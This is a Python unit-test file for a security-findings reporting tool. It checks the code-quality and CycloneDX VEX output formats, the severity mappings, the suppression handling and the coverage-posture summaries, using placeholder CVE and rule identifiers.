class CodeQualityTests(unittest.TestCase):
    def test_shape_and_selection(self):
        report = load()
        issues = json.loads(reports.render(report, "codequality"))
        self.assertIsInstance(issues, list)
        expected = [f for f in report["findings"] if not f["suppressed"] and summary.checkout_path(f)]
        self.assertEqual([i["fingerprint"] for i in issues], [f["fingerprint"] for f in expected])
        for issue in issues:
            self.assertEqual(set(issue) >= {"description", "check_name", "fingerprint", "severity", "location"}, True)
            self.assertIn(issue["severity"], {"info", "minor", "major", "critical", "blocker"})
            self.assertGreaterEqual(issue["location"]["lines"]["begin"], 1)
        severities = {i["check_name"]: i["severity"] for i in issues}
        self.assertEqual(severities["gitleaks/aws-access-token"], "blocker")
        self.assertEqual(severities["gosec/G204"], "critical")
        self.assertEqual(severities["bandit/B323"], "major")
        self.assertEqual(severities["checkov/CKV_AWS_24"], "major")
        self.assertNotIn("trivy/CVE-2099-0002", severities)
        self.assertNotIn("shellcheck/SC2086", severities)
        self.assertNotIn("crab/CRAB-LIC-001", severities)


class VexTests(unittest.TestCase):
    def test_states_ratings_and_affects(self):
        report = load()
        widget = by_rule(report, "CVE-2099-0001")
        widget.update(suppressed=True, exception={"status": "accepted", "reason": "Compensating control",
                                                  "reviewer": "security-team"})
        evil = by_rule(report, "MAL-2026-1234")
        evil.update(suppressed=True, exception={"status": "false_positive", "reason": "Name clash",
                                                "reviewer": "dev-lead"})
        openssl = by_rule(report, "CVE-2099-0002")
        openssl.update(suppressed=True, exception={"status": "not_affected", "justification": "code_not_reachable",
                                                   "reason": "Feature disabled", "reviewer": "platform-team"})
        document = json.loads(reports.render(report, "vex"))
        self.assertEqual((document["bomFormat"], document["specVersion"], document["version"]),
                         ("CycloneDX", "1.6", 1))
        self.assertRegex(document["serialNumber"], r"^urn:uuid:[0-9a-f-]{36}$")
        refs = {component["bom-ref"] for component in document["components"]}
        vulnerabilities = {v["id"]: v for v in document["vulnerabilities"]}
        self.assertEqual(set(vulnerabilities), {"CVE-2099-0001", "MAL-2026-1234", "CVE-2099-0002"})
        for vulnerability in vulnerabilities.values():
            for affected in vulnerability["affects"]:
                self.assertIn(affected["ref"], refs)
        accepted = vulnerabilities["CVE-2099-0001"]
        self.assertEqual(accepted["analysis"], {"state": "exploitable", "response": ["will_not_fix"],
                                                "detail": "Compensating control"})
        self.assertEqual(accepted["ratings"][0], {"score": 9.8, "severity": "critical", "method": "CVSSv31",
                                                  "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                                                  "source": {"name": "nvd"}})
        self.assertEqual(accepted["cwes"], [79])
        self.assertEqual(accepted["affects"][0]["ref"], "pkg:npm/widget@1.0.0")
        self.assertEqual(vulnerabilities["MAL-2026-1234"]["analysis"]["state"], "false_positive")
        not_affected = vulnerabilities["CVE-2099-0002"]["analysis"]
        self.assertEqual((not_affected["state"], not_affected["justification"]),
                         ("not_affected", "code_not_reachable"))

        triage = json.loads(reports.render(load(), "vex"))
        self.assertEqual({v["analysis"]["state"] for v in triage["vulnerabilities"]}, {"in_triage"})
        self.assertNotEqual(triage["serialNumber"], document["serialNumber"])
        self.assertEqual(triage["serialNumber"], json.loads(reports.render(load(), "vex"))["serialNumber"])


class SummaryTests(unittest.TestCase):
    def test_counts_policy_and_ordering(self):
        report = load()
        model = summary.build(report)
        self.assertEqual(model["counts"]["severity"],
                         {"critical": 3, "high": 3, "medium": 3, "low": 0, "info": 0, "unknown": 1})
        self.assertEqual(model["counts"]["suppressed"], 2)
        self.assertEqual(model["policy"]["status"], "failed")
        self.assertEqual([f["rule"] for f in model["top"][:3]], ["CVE-2099-0001", "MAL-2026-1234",
                                                                 "aws-access-token"])
        self.assertEqual(model["posture"]["rating"], "critical")
        self.assertFalse(model["posture"]["coverage_complete"])
        report["errors"] = [{"reason": "timeout"}]
        self.assertEqual(summary.policy_status(report), "incomplete")
        for finding in report["findings"]:
            finding["suppressed"] = True
        self.assertEqual(summary.posture(report)["rating"], "minimal")

    def test_engine_skipped_as_not_applicable_is_not_a_coverage_gap(self):
        report = load()
        report["imports"] = [dict(entry, status="complete") for entry in report["imports"]]
        report["imports"][-1].update(status="skipped", reason="not_applicable")
        self.assertTrue(summary.posture(report)["coverage_complete"])
        self.assertNotIn("coverage", [action["topic"] for action in summary.recommendations(report)])
        report["imports"][-1]["reason"] = "not_installed"
        self.assertFalse(summary.posture(report)["coverage_complete"])
        self.assertIn("coverage", [action["topic"] for action in summary.recommendations(report)])


if __name__ == "__main__":
    unittest.main()
